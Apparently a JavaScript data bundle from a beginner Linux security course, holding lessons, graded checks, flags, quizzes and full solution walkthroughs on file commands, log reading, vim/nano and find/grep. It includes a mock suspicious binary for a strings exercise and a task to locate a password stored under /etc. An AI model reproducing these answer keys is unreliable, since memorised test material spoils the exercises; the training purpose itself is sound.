folders."},{unlocks_after_seconds:100,cost_points:5,text:'`cp "inbox/meeting notes.txt" case/notes/` copies the file with the space. `rm -r` removes a folder and what is in it.',html:"<code>cp &quot;inbox/meeting notes.txt&quot; case/notes/</code> copies the file with the space. <code>rm -r</code> removes a folder and what is in it."},{unlocks_after_seconds:160,cost_points:10,text:"`rm inbox/-old.txt` works because the path no longer starts with a dash. Inside the folder, use `rm ./-old.txt`. Links: `ln -s case/notes/day1.txt today`, and without `-s` for a hard link.",html:"<code>rm inbox/-old.txt</code> works because the path no longer starts with a dash. Inside the folder, use <code>rm ./-old.txt</code>. Links: <code>ln -s case/notes/day1.txt today</code>, and without <code>-s</code> for a hard link."}],quiz:[{id:"q1",prompt:"What does `rm` do with the files it removes?",options:["Removes them. There is no undo","Archives them","Asks you to confirm each one","Moves them to a recycle bin"],correct:0,explanation:"Use `rm -i` to be asked, and list with `ls` first when you use a wildcard.",promptHtml:"What does <code>rm</code> do with the files it removes?",optionsHtml:["Removes them. There is no undo","Archives them","Asks you to confirm each one","Moves them to a recycle bin"],explHtml:"Use <code>rm -i</code> to be asked, and list with <code>ls</code> first when you use a wildcard."},{id:"q2",prompt:"You delete a file that has a second hard link. What happens to the data?",options:["It moves to /tmp","It stays until the last name is removed","It is gone","The link breaks"],correct:1,explanation:"Both names point to the same inode. A symbolic link would break.",promptHtml:"You delete a file that has a second hard link. What happens to the data?",optionsHtml:["It moves to /tmp","It stays until the last name is removed","It is gone","The link breaks"],explHtml:"Both names point to the same inode. A symbolic link would break."},{id:"q3",prompt:"What does `ls file[1-3].txt` match?",options:["file1.txt, file2.txt and file3.txt","Only file1-3.txt","Nothing","All files"],correct:0,explanation:"Square brackets match one character from a range.",promptHtml:"What does <code>ls file[1-3].txt</code> match?",optionsHtml:["file1.txt, file2.txt and file3.txt","Only file1-3.txt","Nothing","All files"],explHtml:"Square brackets match one character from a range."},{id:"q4",prompt:"Who expands the `*` in `cp *.log backup/`?",options:["The kernel","The disk","cp","The shell before cp starts"],correct:3,explanation:"The command only sees the finished list of names. That is why wildcards work with every command.",promptHtml:"Who expands the <code>*</code> in <code>cp *.log backup/</code>?",optionsHtml:["The kernel","The disk","cp","The shell before cp starts"],explHtml:"The command only sees the finished list of names. That is why wildcards work with every command."}],walk:`<ol>
<li><code>mkdir -p case/{logs,notes,evidence}</code></li>
<li><code>touch case/notes/day1.txt</code></li>
<li><code>cp inbox/*.log case/logs/</code></li>
<li><code>mv inbox/photo.jpg case/evidence/door.jpg</code></li>
<li><code>cp &quot;inbox/meeting notes.txt&quot; case/notes/</code></li>
<li><code>file inbox/mystery</code>: PNG image data.</li>
<li><code>rmdir inbox/empty</code>, then <code>rm -r inbox/tmp</code></li>
<li><code>rm inbox/-old.txt</code></li>
<li><code>ln -s case/notes/day1.txt today</code></li>
<li><code>ln case/logs/door.log case/evidence/door.log</code></li>
<li><code>cp -r case case-backup</code></li>
</ol>
`,lessonHtml:`<h2>What you&#39;ll learn</h2>
<ul>
<li>The seven commands you will use every day</li>
<li>How to name many files at once</li>
<li>What a file name really is</li>
</ul>
<h2>Commands</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>touch a.txt</code></td>
<td>Creates an empty file, or updates its date</td>
</tr>
<tr>
<td><code>mkdir -p a/b/c</code></td>
<td>Makes folders, and the ones above if needed</td>
</tr>
<tr>
<td><code>cp a b</code></td>
<td>Copies. <code>-r</code> for folders, <code>-i</code> to ask first, <code>-p</code> to keep dates and rights</td>
</tr>
<tr>
<td><code>mv a b</code></td>
<td>Moves or renames. It is the same thing</td>
</tr>
<tr>
<td><code>rm a</code></td>
<td>Removes. <code>-r</code> for folders, <code>-i</code> to ask first</td>
</tr>
<tr>
<td><code>rmdir a</code></td>
<td>Removes a folder, only if it is empty</td>
</tr>
<tr>
<td><code>ln -s target name</code></td>
<td>Makes a symbolic link</td>
</tr>
<tr>
<td><code>stat a</code></td>
<td>Everything the file system knows about a file</td>
</tr>
<tr>
<td><code>file a</code></td>
<td>Works out what is inside, whatever the name says</td>
</tr>
<tr>
<td><code>mktemp</code></td>
<td>Makes a temporary file with a name nobody can guess</td>
</tr>
<tr>
<td><code>shred -u a</code></td>
<td>Overwrites, then removes. Not reliable on SSDs</td>
</tr>
</tbody></table></div>
<h2>Many names at once</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Pattern</th>
<th>Matches</th>
</tr>
</thead>
<tbody><tr>
<td><code>*</code></td>
<td>Anything, also nothing</td>
</tr>
<tr>
<td><code>?</code></td>
<td>Exactly one character</td>
</tr>
<tr>
<td><code>[abc]</code>, <code>[0-9]</code></td>
<td>One character from the set</td>
</tr>
<tr>
<td><code>{a,b,c}</code></td>
<td>Not a match: it writes out every version</td>
</tr>
</tbody></table></div>
<p>The <strong>shell</strong> replaces the pattern before the command runs. Try <code>echo *.log</code> to see what a command would get. Do that before every <code>rm</code> with a <code>*</code>.</p>
<h2>Awkward names</h2>
<ul>
<li><strong>Spaces:</strong> <code>&quot;meeting notes.txt&quot;</code> or <code>meeting\\ notes.txt</code>.</li>
<li><strong>Leading dash:</strong> <code>./-old.txt</code>, or <code>rm -- -old.txt</code>. Two dashes mean &quot;no more options&quot;.</li>
<li>Linux cares about capitals. <code>Notes.txt</code> and <code>notes.txt</code> are two files.</li>
</ul>
<h2>Links and inodes</h2>
<p>A file&#39;s data and details live in an <strong>inode</strong>. A name in a folder only points to it.</p>
<ul>
<li>A <strong>hard link</strong> is a second name for the same inode. Remove one, the other still works.</li>
<li>A <strong>symbolic link</strong> is a small file that holds a path. Remove the target and it breaks.</li>
</ul>
<p><code>ls -li</code> shows the inode number. The number after the permissions counts the names.</p>
<h2>Further reading</h2>
<ul>
<li><a href="https://www.gnu.org/software/coreutils/manual/coreutils.html" target="_blank" rel="noopener noreferrer">GNU Coreutils manual</a></li>
</ul>
`,module:"02-linux-101"},{schema_version:1,id:"04-reading-files",title:"Read anything",summary:"Peek at huge logs without drowning in them, compare two versions, and read what is hidden in a program.",track:"core",difficulty:"beginner",estimated_minutes:25,tags:["linux","logs","less","diff","strings"],objectives:["Pick the right command for the size of the file","Search inside a pager","Compare files and look inside binary ones"],standards:{mitre_attack:["T1005","T1027"],nist:["SP 800-92"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","files","editor","guide"],open:["terminal"],files:[{path:"/home/learner/configs/sshd-monday.conf",content:`Port 22
LoginGraceTime 2m
PermitRootLogin no
MaxAuthTries 6
PubkeyAuthentication yes
PasswordAuthentication yes
X11Forwarding no
PrintMotd no
`,age:2},{path:"/home/learner/configs/sshd-tuesday.conf",content:`Port 22
LoginGraceTime 2m
PermitRootLogin yes
MaxAuthTries 6
PubkeyAuthentication yes
PasswordAuthentication yes
X11Forwarding no
PrintMotd no
`,age:1},{path:"/home/learner/configs/updater",binary:!0,mode:"755",content:"ELF\0\0\0\0\0\0\0\0\0\0>\0%NOISE5%\0/lib64/ld-linux-x86-64.so.2\0libc.so.6\0puts\0connect\0\0Checking for updates...\0http://203.0.113.50/check\0SHELLSCHOOL{strings_tell_tales}\0%NOISE6%"}]},checks:[{id:"cat",title:"Print `notes.txt` with line numbers",detail:"Look for an option of `cat`, or use `nl`.",type:"simulated_state",condition:"typed(/^(cat -\\w*n\\w* |nl )/) && read(/home/learner/notes.txt)",titleHtml:"Print <code>notes.txt</code> with line numbers",detailHtml:"Look for an option of <code>cat</code>, or use <code>nl</code>."},{id:"head",title:"Show only the first 5 lines of `/var/log/auth.log`",type:"simulated_state",condition:"typed(/^head (-n ?5|-5) .*auth\\.log/)",titleHtml:"Show only the first 5 lines of <code>/var/log/auth.log</code>"},{id:"tail",title:"Show only the last 3 lines of `/var/log/auth.log`",type:"simulated_state",condition:"typed(/^tail (-n ?3|-3) .*auth\\.log/)",titleHtml:"Show only the last 3 lines of <code>/var/log/auth.log</code>"},{id:"wc",title:"How many lines does `/var/log/syslog` have?",detail:"`wc` counts lines, words and bytes.",type:"answer_submitted",prompt:"Lines",accept:["340"],titleHtml:"How many lines does <code>/var/log/syslog</code> have?",detailHtml:"<code>wc</code> counts lines, words and bytes."},{id:"less",title:"Open `/var/log/syslog` in `less`. Search for ERROR, jump to the end, then leave",detail:"`/ERROR` and Enter, `G` for the end, `q` to leave.",type:"simulated_state",condition:"pager-search && pager-end && pager-quit",titleHtml:"Open <code>/var/log/syslog</code> in <code>less</code>. Search for ERROR, jump to the end, then leave",detailHtml:"<code>/ERROR</code> and Enter, <code>G</code> for the end, <code>q</code> to leave."},{id:"follow",title:"Follow the log live with `tail -f`, then stop",type:"simulated_state",condition:"tried(/^tail .*-\\w*f/) && ctrlc",titleHtml:"Follow the log live with <code>tail -f</code>, then stop"},{id:"diff",title:"The ssh settings changed between Monday and Tuesday. Which setting?",detail:"Compare the two files in `configs`.",type:"answer_submitted",prompt:"Setting",accept:["PermitRootLogin","PermitRootLogin yes"],wrong:"Lines that start with < come from the first file, and > from the second.",titleHtml:"The ssh settings changed between Monday and Tuesday. Which setting?",detailHtml:"Compare the two files in <code>configs</code>."},{id:"hexd",title:"Look at the first bytes of `configs/updater` in hex",detail:"`xxd` or `hexdump -C`. Pipe it into `head` so it stops early.",type:"simulated_state",condition:"typed(/^(xxd|hexdump) .*updater/)",titleHtml:"Look at the first bytes of <code>configs/updater</code> in hex",detailHtml:"<code>xxd</code> or <code>hexdump -C</code>. Pipe it into <code>head</code> so it stops early."},{id:"str",title:"Find the flag inside that program without running it",detail:"`strings` prints only the readable parts.",type:"flag_submitted",flag_id:"flag-1",titleHtml:"Find the flag inside that program without running it",detailHtml:"<code>strings</code> prints only the readable parts."},{id:"tac",title:"Print the end of a file first, using `tac`",type:"simulated_state",condition:"ran(tac)",titleHtml:"Print the end of a file first, using <code>tac</code>"}],flags:[{id:"flag-1",value:"SHELLSCHOOL{strings_tell_tales}",points:100,awarded_for:"Reading strings in a binary"}],hints:[{unlocks_after_seconds:40,cost_points:5,text:"`head -n 5 file` and `tail -n 3 file` take the number after `-n`.",html:"<code>head -n 5 file</code> and <code>tail -n 3 file</code> take the number after <code>-n</code>."},{unlocks_after_seconds:100,cost_points:5,text:"`wc -l /var/log/syslog` counts lines. `diff configs/sshd-monday.conf configs/sshd-tuesday.conf` shows only what differs.",html:"<code>wc -l /var/log/syslog</code> counts lines. <code>diff configs/sshd-monday.conf configs/sshd-tuesday.conf</code> shows only what differs."},{unlocks_after_seconds:160,cost_points:10,text:"`xxd configs/updater | head`, then `strings configs/updater`. The flag is near the end.",html:"<code>xxd configs/updater | head</code>, then <code>strings configs/updater</code>. The flag is near the end."}],quiz:[{id:"q1",prompt:"A log file is 4 GB. Which command do you open it with?",options:["nano","less","tac","cat"],correct:1,explanation:"`less` reads only what it shows. `cat` would print for minutes.",promptHtml:"A log file is 4 GB. Which command do you open it with?",optionsHtml:["nano","less","tac","cat"],explHtml:"<code>less</code> reads only what it shows. <code>cat</code> would print for minutes."},{id:"q2",prompt:"What does `tail -f` do?",options:["Formats the file","Keeps running and prints new lines as they are written","Deletes the end","Shows the first lines"],correct:1,explanation:"Perfect for watching a log while you test something in another window.",promptHtml:"What does <code>tail -f</code> do?",optionsHtml:["Formats the file","Keeps running and prints new lines as they are written","Deletes the end","Shows the first lines"],explHtml:"Perfect for watching a log while you test something in another window."},{id:"q3",prompt:"Why is `strings` a good first step with an unknown program?",options:["It runs it safely","It decrypts it","It removes viruses","It shows addresses, messages and file names without running it"],correct:3,explanation:"Looking is safe. Running is not.",promptHtml:"Why is <code>strings</code> a good first step with an unknown program?",optionsHtml:["It runs it safely","It decrypts it","It removes viruses","It shows addresses, messages and file names without running it"],explHtml:"Looking is safe. Running is not."}],walk:`<ol>
<li><code>cat -n notes.txt</code></li>
<li><code>head -n 5 /var/log/auth.log</code></li>
<li><code>tail -n 3 /var/log/auth.log</code></li>
<li><code>wc -l /var/log/syslog</code>: 340</li>
<li><code>less /var/log/syslog</code>, then <code>/ERROR</code> Enter, <code>G</code>, <code>q</code></li>
<li><code>tail -f /var/log/syslog</code>, then Ctrl+C</li>
<li><code>diff configs/sshd-monday.conf configs/sshd-tuesday.conf</code>: PermitRootLogin went from no to yes.</li>
<li><code>xxd configs/updater | head</code></li>
<li><code>strings configs/updater</code></li>
<li><code>tac notes.txt</code></li>
</ol>
`,lessonHtml:`<h2>What you&#39;ll learn</h2>
<ul>
<li>Which command fits which file</li>
<li>How to move around in a pager</li>
<li>How to compare files and look inside programs</li>
</ul>
<h2>Pick by size</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Best for</th>
</tr>
</thead>
<tbody><tr>
<td><code>cat</code></td>
<td>Short files. <code>-n</code> numbers the lines, <code>-A</code> shows hidden characters</td>
</tr>
<tr>
<td><code>less</code></td>
<td>Long files. Scroll, search, leave with <code>q</code></td>
</tr>
<tr>
<td><code>more</code></td>
<td>The older, simpler pager</td>
</tr>
<tr>
<td><code>head</code>, <code>tail</code></td>
<td>The first or last lines. <code>-n 20</code> picks how many</td>
</tr>
<tr>
<td><code>tail -f</code></td>
<td>Watching a file grow</td>
</tr>
<tr>
<td><code>wc</code></td>
<td>Counting. <code>-l</code> lines, <code>-w</code> words, <code>-c</code> bytes</td>
</tr>
<tr>
<td><code>nl</code></td>
<td>Numbering lines</td>
</tr>
<tr>
<td><code>tac</code>, <code>rev</code></td>
<td>Last line first, or each line backwards</td>
</tr>
<tr>
<td><code>fold -w 80</code></td>
<td>Breaking long lines</td>
</tr>
</tbody></table></div>
<h2>Inside <code>less</code> and <code>man</code></h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Key</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td>Space, <code>b</code></td>
<td>Page down, page up</td>
</tr>
<tr>
<td><code>g</code>, <code>G</code></td>
<td>Start, end</td>
</tr>
<tr>
<td><code>/word</code></td>
<td>Search forward. <code>?word</code> searches back</td>
</tr>
<tr>
<td><code>n</code>, <code>N</code></td>
<td>Next and previous match</td>
</tr>
<tr>
<td><code>q</code></td>
<td>Leave</td>
</tr>
</tbody></table></div>
<h2>Comparing</h2>
<ul>
<li><code>diff a b</code> prints the lines that differ. <code>&lt;</code> is the first file, <code>&gt;</code> the second. <code>-u</code> gives the style used by Git.</li>
<li><code>cmp a b</code> finds the first byte that differs. Good for binary files.</li>
<li><code>comm a b</code> compares two sorted lists: only in a, only in b, in both.</li>
</ul>
<p>When something broke overnight, compare today&#39;s settings with yesterday&#39;s. It is often one line.</p>
<h2>Binary files</h2>
<p>Do not <code>cat</code> a program. The bytes confuse the terminal. (If that happens, type <code>reset</code>.)</p>
<ul>
<li><code>file x</code> says what it is.</li>
<li><code>strings x</code> prints readable text of four characters or more.</li>
<li><code>xxd x</code> and <code>hexdump -C x</code> show the raw bytes.</li>
</ul>
<h2>Where logs live</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>File</th>
<th>Holds</th>
</tr>
</thead>
<tbody><tr>
<td><code>/var/log/auth.log</code></td>
<td>Logins and sudo</td>
</tr>
<tr>
<td><code>/var/log/syslog</code></td>
<td>Almost everything else</td>
</tr>
<tr>
<td><code>/var/log/nginx/</code></td>
<td>Web requests</td>
</tr>
<tr>
<td><code>/var/log/dpkg.log</code></td>
<td>Installed packages</td>
</tr>
</tbody></table></div>
<h2>Further reading</h2>
<ul>
<li><a href="https://csrc.nist.gov/pubs/sp/800/92/final" target="_blank" rel="noopener noreferrer">NIST SP 800-92: Guide to Computer Security Log Management</a></li>
</ul>
`,module:"02-linux-101"},{schema_version:1,id:"05-nano-and-vim",title:"Edit files with nano and vim",summary:"One editor you can use right away, and one that is on every server. Learn to leave both.",track:"core",difficulty:"beginner",estimated_minutes:25,tags:["linux","editors","vim","nano"],objectives:["Edit and save with nano","Use the vim modes without panic","Change many lines at once"],standards:{mitre_attack:["T1565.001"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","files","guide"],open:["terminal"],files:[{path:"/home/learner/shopping.txt",content:`coffee
milk
rope
lantern oil
`},{path:"/home/learner/app.conf",content:`# berth display settings
name=berth-display
listen_port=8080
admin_port=8080
status_port=8080
debug=true
colour=green
`},{path:"/home/learner/letter.txt",content:`Dear harbour master,

DELETE THIS LINE
The lantern on berth 4 is broken.
Please send somebody.

Yours, Mira
`}]},checks:[{id:"n1",title:"Open `shopping.txt` in nano, add a line that says `biscuits`, and save",detail:"Ctrl+O then Enter saves. Ctrl+X leaves.",type:"simulated_state",condition:"nano-saved && has(/home/learner/shopping.txt, /^biscuits$/m)",titleHtml:"Open <code>shopping.txt</code> in nano, add a line that says <code>biscuits</code>, and save",detailHtml:"Ctrl+O then Enter saves. Ctrl+X leaves."},{id:"n2",title:"In nano, search for a word with Ctrl+W",type:"simulated_state",condition:"nano-search",titleHtml:"In nano, search for a word with Ctrl+W"},{id:"v1",title:"Open `letter.txt` in vim and leave again without changing anything",detail:"Type `:q` and press Enter.",type:"simulated_state",condition:"vim-quit",titleHtml:"Open <code>letter.txt</code> in vim and leave again without changing anything",detailHtml:"Type <code>:q</code> and press Enter."},{id:"v2",title:"In vim, delete the line `DELETE THIS LINE` with `dd`",detail:"Move onto it with the arrow keys first. Then save with `:wq`.",type:"simulated_state",condition:"vim-dd && !has(/home/learner/letter.txt, /DELETE THIS LINE/) && has(/home/learner/letter.txt, /lantern on berth 4/)",titleHtml:"In vim, delete the line <code>DELETE THIS LINE</code> with <code>dd</code>",detailHtml:"Move onto it with the arrow keys first. Then save with <code>:wq</code>."},{id:"v3",title:"Add `P.S. Bring a ladder.` at the end of the letter and save",detail:"`G` goes to the last line and `o` opens a new one below it. Escape ends typing.",type:"simulated_state",condition:"vim-insert && has(/home/learner/letter.txt, /ladder/)",titleHtml:"Add <code>P.S. Bring a ladder.</code> at the end of the letter and save",detailHtml:"<code>G</code> goes to the last line and <code>o</code> opens a new one below it. Escape ends typing."},{id:"v4",title:"Undo something with `u`, and copy a line with `yy` and `p`",type:"simulated_state",condition:"vim-u && vim-yy && vim-p",titleHtml:"Undo something with <code>u</code>, and copy a line with <code>yy</code> and <code>p</code>"},{id:"v5",title:"Make a mess in any file, then leave without saving",detail:"`:q!` throws your changes away.",type:"simulated_state",condition:"vim-force",titleHtml:"Make a mess in any file, then leave without saving",detailHtml:"<code>:q!</code> throws your changes away."},{id:"v6",title:"In `app.conf`, change every 8080 to 8443 with one command",detail:"`:%s/old/new/g` replaces everywhere. Then save.",type:"simulated_state",condition:"vim-sub && has(/home/learner/app.conf, /listen_port=8443\\nadmin_port=8443\\nstatus_port=8443/)",titleHtml:"In <code>app.conf</code>, change every 8080 to 8443 with one command",detailHtml:"<code>:%s/old/new/g</code> replaces everywhere. Then save."},{id:"v7",title:"Also set `debug` to `false` and save",detail:"Search with `/debug`.",type:"simulated_state",condition:"has(/home/learner/app.conf, /^debug=false$/m)",titleHtml:"Also set <code>debug</code> to <code>false</code> and save",detailHtml:"Search with <code>/debug</code>."}],flags:[],hints:[{unlocks_after_seconds:40,cost_points:5,text:"In nano you type straight away. In vim you start in normal mode, where letters are commands. Press `i` to type and Escape to stop typing.",html:"In nano you type straight away. In vim you start in normal mode, where letters are commands. Press <code>i</code> to type and Escape to stop typing."},{unlocks_after_seconds:100,cost_points:5,text:"If vim acts strangely, press Escape once or twice. Then `:q!` and Enter always gets you out.",html:"If vim acts strangely, press Escape once or twice. Then <code>:q!</code> and Enter always gets you out."},{unlocks_after_seconds:170,cost_points:10,text:"`vim app.conf`, then `:%s/8080/8443/g` Enter, `/debug` Enter, `:s/true/false/` Enter, `:wq` Enter.",html:"<code>vim app.conf</code>, then <code>:%s/8080/8443/g</code> Enter, <code>/debug</code> Enter, <code>:s/true/false/</code> Enter, <code>:wq</code> Enter."}],quiz:[{id:"q1",prompt:"You are typing in vim, but letters do strange things. Why?",options:["The file is read-only","Caps lock is off","You are in normal mode where keys are commands","The keyboard is broken"],correct:2,explanation:"Press `i` to get into insert mode.",promptHtml:"You are typing in vim, but letters do strange things. Why?",optionsHtml:["The file is read-only","Caps lock is off","You are in normal mode where keys are commands","The keyboard is broken"],explHtml:"Press <code>i</code> to get into insert mode."},{id:"q2",prompt:"How do you leave vim and throw away your changes?",options:["Ctrl+X",":q!",":wq","Ctrl+C"],correct:1,explanation:"`:q` refuses if there are changes. The `!` means you are sure.",promptHtml:"How do you leave vim and throw away your changes?",optionsHtml:["Ctrl+X",":q!",":wq","Ctrl+C"],explHtml:"<code>:q</code> refuses if there are changes. The <code>!</code> means you are sure."},{id:"q3",prompt:"Why learn vim at all?",options:["It is prettier","It is required by law","It is newer","A simple form of it is on almost every Unix system, even tiny ones"],correct:3,explanation:"On a broken server or a small device it may be the only editor there is.",promptHtml:"Why learn vim at all?",optionsHtml:["It is prettier","It is required by law","It is newer","A simple form of it is on almost every Unix system, even tiny ones"],explHtml:"On a broken server or a small device it may be the only editor there is."}],walk:`<ol>
<li><code>nano shopping.txt</code>. Go to the end, type biscuits. Ctrl+W, type milk, Enter. Ctrl+O, Enter, Ctrl+X.</li>
<li><code>vim letter.txt</code>, then <code>:q</code> Enter.</li>
<li><code>vim letter.txt</code>. Go down two lines, <code>dd</code>. Then <code>G</code>, <code>o</code>, type the P.S., Escape. <code>:wq</code> Enter.</li>
<li><code>vim shopping.txt</code>. <code>yy</code>, <code>p</code>, <code>u</code>, then <code>:q!</code> Enter.</li>
<li><code>vim app.conf</code>. <code>:%s/8080/8443/g</code> Enter. <code>/debug</code> Enter. <code>:s/true/false/</code> Enter. <code>:wq</code> Enter.</li>
</ol>
`,lessonHtml:`<h2>What you&#39;ll learn</h2>
<ul>
<li>How to edit a file on a machine with no desktop</li>
<li>How vim thinks</li>
<li>How to change a setting everywhere at once</li>
</ul>
<h2>nano</h2>
<p>Type, and it types. The bottom two lines list the keys. <code>^</code> means Ctrl.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Key</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>Ctrl+O</code>, Enter</td>
<td>Save</td>
</tr>
<tr>
<td><code>Ctrl+X</code></td>
<td>Leave</td>
</tr>
<tr>
<td><code>Ctrl+W</code></td>
<td>Search</td>
</tr>
<tr>
<td><code>Ctrl+K</code>, <code>Ctrl+U</code></td>
<td>Cut a line, paste it</td>
</tr>
<tr>
<td><code>Ctrl+C</code></td>
<td>Show where you are</td>
</tr>
</tbody></table></div>
<h2>vim</h2>
<p><code>vim</code> is the improved version of <code>vi</code>, which is older and even more common. What you learn here works in both.</p>
<p>vim has <strong>modes</strong>. It starts in normal mode, where every key is a command. That feels wrong for a day and fast for the rest of your life.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Mode</th>
<th>Get there with</th>
<th>For</th>
</tr>
</thead>
<tbody><tr>
<td>Normal</td>
<td>Escape</td>
<td>Moving, deleting, copying</td>
</tr>
<tr>
<td>Insert</td>
<td><code>i</code>, <code>a</code>, <code>o</code></td>
<td>Typing</td>
</tr>
<tr>
<td>Command</td>
<td><code>:</code></td>
<td>Saving, leaving, replacing</td>
</tr>
<tr>
<td>Visual</td>
<td><code>v</code>, <code>V</code></td>
<td>Selecting</td>
</tr>
</tbody></table></div>
<h3>Moving</h3>
<p><code>h j k l</code> or the arrows. <code>w</code> and <code>b</code> jump by word. <code>0</code> and <code>$</code> go to the start and end of the line. <code>gg</code> and <code>G</code> go to the start and end of the file. <code>12G</code> goes to line 12.</p>
<h3>Changing</h3>
<div class="md-t"><table>
<thead>
<tr>
<th>Keys</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>x</code></td>
<td>Delete a character</td>
</tr>
<tr>
<td><code>dd</code>, <code>3dd</code></td>
<td>Delete a line, or three</td>
</tr>
<tr>
<td><code>yy</code>, <code>p</code></td>
<td>Copy a line, paste it below</td>
</tr>
<tr>
<td><code>u</code>, <code>Ctrl+R</code></td>
<td>Undo, redo</td>
</tr>
<tr>
<td><code>cw</code></td>
<td>Change a word</td>
</tr>
<tr>
<td><code>r</code></td>
<td>Replace one character</td>
</tr>
<tr>
<td><code>.</code></td>
<td>Do the last change again</td>
</tr>
</tbody></table></div>
<h3>The colon commands</h3>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>:w</code></td>
<td>Save</td>
</tr>
<tr>
<td><code>:q</code></td>
<td>Leave</td>
</tr>
<tr>
<td><code>:wq</code> or <code>ZZ</code></td>
<td>Save and leave</td>
</tr>
<tr>
<td><code>:q!</code></td>
<td>Leave and throw changes away</td>
</tr>
<tr>
<td><code>:%s/a/b/g</code></td>
<td>Replace a with b in the whole file</td>
</tr>
<tr>
<td><code>:set number</code></td>
<td>Show line numbers</td>
</tr>
<tr>
<td><code>/word</code>, <code>n</code></td>
<td>Search, next match</td>
</tr>
</tbody></table></div>
<h2>A safe habit</h2>
<p>Copy a settings file before you edit it: <code>cp app.conf app.conf.bak</code>. Then <code>diff</code> shows exactly what you changed.</p>
<h2>Further reading</h2>
<ul>
<li><a href="https://www.vim.org/docs.php" target="_blank" rel="noopener noreferrer">Vim documentation</a></li>
<li><a href="https://www.nano-editor.org/docs.php" target="_blank" rel="noopener noreferrer">GNU nano manual</a></li>
</ul>
`,module:"02-linux-101"},{schema_version:1,id:"06-find-and-grep",title:"Find anything",summary:"Search a whole server by name, size, age and owner, then search inside files with grep.",track:"core",difficulty:"beginner",estimated_minutes:25,tags:["linux","find","grep","regex"],objectives:["Search by any property of a file","Search text with patterns","Act on every match"],standards:{mitre_attack:["T1083","T1552.001"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","files","guide"],open:["terminal"],files:[{path:"/var/cache/depot/north/old/lost-manifest.txt",owner:"root",content:`Container HLXU884120, berth 2. Found behind the vending machine.
`,age:30},{path:"/srv/share/draft-budget.txt",owner:"marcus",group:"analysts",content:`do not share yet
`,age:6},{path:"/etc/cron.d/night-job",owner:"root",content:`15 3 * * * root /usr/local/bin/night-job.sh
`,age:.3},{path:"/home/learner/scratch/one.tmp",content:`1
`},{path:"/home/learner/scratch/two.tmp",content:`2
`},{path:"/home/learner/scratch/deep/three.tmp",content:`3
`},{path:"/home/learner/scratch/keep.txt",content:`keep me
`},{path:"/opt/harbour-sync/doc/old/CHANGES",owner:"root",content:`2.6 faster retries
2.5 fixed depot names
build tag SHELLSCHOOL{grep_finds_it_all}
2.4 first public version
`,age:200}]},checks:[{id:"name",title:"Somewhere on this computer is `lost-manifest.txt`. Which folder is it in?",detail:"`find / -name ...` looks everywhere. Add `2>/dev/null` to hide the permission errors.",type:"answer_submitted",prompt:"Full path of the folder",accept:["/var/cache/depot/north/old","/var/cache/depot/north/old/","/var/cache/depot/north/old/lost-manifest.txt"],titleHtml:"Somewhere on this computer is <code>lost-manifest.txt</code>. Which folder is it in?",detailHtml:"<code>find / -name ...</code> looks everywhere. Add <code>2&gt;/dev/null</code> to hide the permission errors."},{id:"conf",title:"How many files under `/etc` end in `.conf`?",type:"answer_submitted",prompt:"Files",accept:["3","three"],titleHtml:"How many files under <code>/etc</code> end in <code>.conf</code>?"},{id:"size",title:"Which file under `/var/log` is larger than 100 KB?",detail:"`-size +100k`",type:"answer_submitted",prompt:"File name",accept:["access.log","/var/log/nginx/access.log"],titleHtml:"Which file under <code>/var/log</code> is larger than 100 KB?",detailHtml:"<code>-size +100k</code>"},{id:"new",title:"Something in `/etc` changed in the last day. What?",detail:"`-mtime -1` means less than one day ago. Attackers love this folder.",type:"answer_submitted",prompt:"File name",accept:["night-job","/etc/cron.d/night-job"],wrong:"Add -type f so you only see files.",titleHtml:"Something in <code>/etc</code> changed in the last day. What?",detailHtml:"<code>-mtime -1</code> means less than one day ago. Attackers love this folder."},{id:"own",title:"Which file in `/srv/share` belongs to marcus?",detail:"`-user`",type:"answer_submitted",prompt:"File name",accept:["draft-budget.txt","/srv/share/draft-budget.txt"],titleHtml:"Which file in <code>/srv/share</code> belongs to marcus?",detailHtml:"<code>-user</code>"},{id:"exec",title:"Delete every `.tmp` file under `scratch`, and nothing else, with one `find` command",detail:"`-delete`, or `-exec rm {} \\;`. Run it without the delete part first.",type:"simulated_state",condition:"typed(/^find .*(-delete|-exec)/) && gone(/home/learner/scratch/one.tmp) && gone(/home/learner/scratch/two.tmp) && gone(/home/learner/scratch/deep/three.tmp) && exists(/home/learner/scratch/keep.txt)",titleHtml:"Delete every <code>.tmp</code> file under <code>scratch</code>, and nothing else, with one <code>find</code> command",detailHtml:"<code>-delete</code>, or <code>-exec rm {} \\;</code>. Run it without the delete part first."},{id:"which",title:"Find out which file runs when you type `python3`",type:"simulated_state",condition:"typed(/^(which|whereis|type|command -v) .*python3/)",titleHtml:"Find out which file runs when you type <code>python3</code>"},{id:"g1",title:"How many lines in `/var/log/syslog` contain `error`, in any mix of capitals?",detail:"`-i` ignores case and `-c` counts.",type:"answer_submitted",prompt:"Lines",accept:["43"],titleHtml:"How many lines in <code>/var/log/syslog</code> contain <code>error</code>, in any mix of capitals?",detailHtml:"<code>-i</code> ignores case and <code>-c</code> counts."},{id:"g2",title:"A password is written in a file under `/etc`. Which file?",detail:"`grep -r` searches a whole folder.",type:"answer_submitted",prompt:"Path",accept:["/etc/harbour-sync/sync.conf","sync.conf"],titleHtml:"A password is written in a file under <code>/etc</code>. Which file?",detailHtml:"<code>grep -r</code> searches a whole folder."},{id:"g3",title:"Show `/etc/ssh/sshd_config` without comments and empty lines",detail:"`-v` turns a match around. `^#` means a hash at the start and `^$` an empty line.",type:"simulated_state",condition:"typed(/^e?grep .*-\\w*v.*sshd_config/)",titleHtml:"Show <code>/etc/ssh/sshd_config</code> without comments and empty lines",detailHtml:"<code>-v</code> turns a match around. 